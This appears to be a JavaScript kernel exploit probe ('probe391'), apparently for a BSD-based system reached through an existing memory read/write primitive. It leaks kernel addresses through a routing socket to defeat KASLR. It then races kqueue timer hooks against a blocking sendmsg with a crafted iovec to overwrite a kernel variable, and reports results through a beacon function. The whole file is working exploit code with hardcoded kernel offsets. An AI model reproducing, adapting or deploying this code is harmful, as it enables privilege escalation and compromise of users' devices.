// probe391 — armD first (takes hooks #1-64), then a blocking sendmsg takes
// hook #65 and holds it 200 ms. Coupled diagnostic + write:
//   pollD = 64  -> the first 64 head hooks were pending; #65 likely too
//   post129 EINVAL -> write32(maxfilesperproc,128) landed on #65
// Uniform calibration (no offset) because the offset a=2400 produced no
// backlog; the experimental 64/64 boots came from this uniform a.
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, write: 4, recvfrom: 29, nanosleep: 240, poll: 209 };
const CLOCK_MONOTONIC = 4;
const K = 1100, M = 64, BASE_NS = 100000, CAL_NS = 200000;
const P391_SOL_SOCKET = 0xffff, P391_SO_SNDBUF = 0x1001, P391_SO_SNDTIMEO = 0x1005, P391_MSG_DONTWAIT = 0x80;
const P391_SCG = 0xffffffff83b5c310n, P391_RET180 = 0xffffffff80d08650n;
const P391_THUNK0 = 0xffffffff80472868n, P391_MAXF0 = 0xffffffff83b60428n;
const P391_BIG = 129, P391_VAL = 128;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let opt = 0, rtmts = 0, pbig = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, kqD = -1, rtmFd = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, leakOk = 0, P391_SLIDE = 0n, rtmRecv = -2;
let basePoll = -2, post129 = -2, post129e = -1, pollD = -2, late129 = -2, late129e = -1, pollD2 = -2;
let armC = -2, closeC = -2, armD = -2, sendC = -2, sendE = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function buildIov() {
  const thunk = P391_THUNK0 + P391_SLIDE;
  const target = P391_MAXF0 + P391_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P391_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P391_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  opt = malloc(16); rtmts = malloc(16); pbig = malloc(P391_BIG * 8);
  clk0 = malloc(16); clk1 = malloc(16);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000000n); // 200 ms
  write32(opt, 5);
  write64(rtmts, 0n); write64(rtmts + 8, 10000000n);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    writeRtmMsg();
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P391_SOL_SOCKET, P391_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P391_SOL_SOCKET, P391_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' },
      { rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 0x8000, P391_MSG_DONTWAIT, 0, 0], tag: 'fillbig' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'rtmsopt' },
      { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'rtmwrite' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [rtmts, 0], tag: 'rtmsleep' },
      { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0, 0, 0], tag: 'rtmrecv' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'rtmclose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    fillCalib(); buildBig();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P391_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    if (!leakOk) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    fillBurst(); buildIov(); fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armC' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeC' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
      { rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P391_BIG, 0], tag: 'post129' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'pollD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P391_BIG, 0], tag: 'late129' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'pollD2' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqD = num(v[3]); rtmFd = num(v[4]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    rtmRecv = num(v[7]);
    try {
      const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
      const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
      const s1 = a - P391_SCG, s2 = b - P391_RET180;
      const ok = (x) => x >= 0n && x < 0x80000000n;
      if (ok(s1) && s1 === s2) { P391_SLIDE = s1; leakOk = 1; } else leakOk = 0;
      beacon('P391L', `recv=${rtmRecv}|slide=0x${P391_SLIDE.toString(16)}|ok=${leakOk}`);
    } catch (x) { leakOk = 0; beacon('P391L', `recv=${rtmRecv}|fail`); }
    return false;
  }
  if (R === 2) {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else calOk = 0;
    } catch (x) { calOk = -1; }
    basePoll = num(v[5]);
    beacon('P391CAL', `a=${aNs.toFixed(2)}ns|ok=${calOk}|basePoll129=${basePoll}`);
    return false;
  }
  if (R === 3) {
    armC = num(v[1]); closeC = num(v[2]); armD = num(v[3]); sendC = num(v[4]);
    const ep = v[5]; if (ep !== null && ep !== undefined) sendE = errnoAt(ep);
    beacon('P391B', `armC=${armC}|closeC=${closeC}|armD=${armD}|send=${sendC}/${sendE}|a=${aNs.toFixed(1)}`);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]); pollD = num(v[2]);
    const ep = v[3]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    beacon('P391P', `post129=${post129}/${post129e}|pollD=${pollD}`);
    return false;
  }
  late129 = num(v[1]); pollD2 = num(v[2]);
  const ep = v[3]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P391LATE', `late129=${late129}/${late129e}|pollD2=${pollD2}`);
  return false;
}
function poc_finish() {
  beacon('P391', `slide=0x${P391_SLIDE.toString(16)}|leak=${leakOk}|a=${aNs.toFixed(1)}|base=${basePoll}|send=${sendC}/${sendE}|post129=${post129}/${post129e}|pollD=${pollD}/${pollD2}|late=${late129}/${late129e}`);
}
